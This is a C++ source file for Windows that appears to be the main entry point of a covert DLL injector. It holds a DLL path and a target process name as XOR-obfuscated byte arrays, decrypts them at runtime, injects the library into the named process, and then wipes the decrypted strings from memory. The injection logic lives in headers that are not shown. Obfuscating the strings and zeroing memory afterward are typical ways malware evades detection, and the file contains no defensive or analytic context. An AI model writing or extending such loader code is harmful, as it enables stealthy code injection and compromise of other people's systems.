#include <Windows.h>
#include <stdio.h>

#include <cstring>

#include "api_table.h"
#include "injector.h"
#include "xor_strings.h"

namespace {

char kEncryptedDllPath[] = {
    0x08, 0x2A, 0x39, 0x19, 0x36, 0x33, 0x3F, 0x34,
    0x2E, 0x74, 0x3E, 0x36, 0x36, 0x5A, 0x00
};

wchar_t kEncryptedTargetProcess[] = {
    0x39, 0x28, 0x23, 0x2A, 0x2E, 0x35, 0x74, 0x3F,
    0x22, 0x3F, 0x5A, 0x00
};

}  // namespace

int main() {
    if (!InitializeApiTable()) {
        printf("Init failed\n");
        return 1;
    }

    char dllPath[32];
    std::memcpy(dllPath, kEncryptedDllPath, sizeof(kEncryptedDllPath));
    XorDecrypt(dllPath, 14);

    wchar_t targetProcessName[32];
    std::memcpy(targetProcessName, kEncryptedTargetProcess, sizeof(kEncryptedTargetProcess));
    XorDecrypt(targetProcessName, 11);

    const bool injected = InjectLibraryIntoProcess(targetProcessName, dllPath);

    SecureZeroMemory(dllPath, sizeof(dllPath));
    SecureZeroMemory(targetProcessName, sizeof(targetProcessName));

    if (injected) {
        printf("Injection successful. Keeping process alive. Press Enter to exit...\n");
        getchar();
    }

    return injected ? 0 : 1;
}
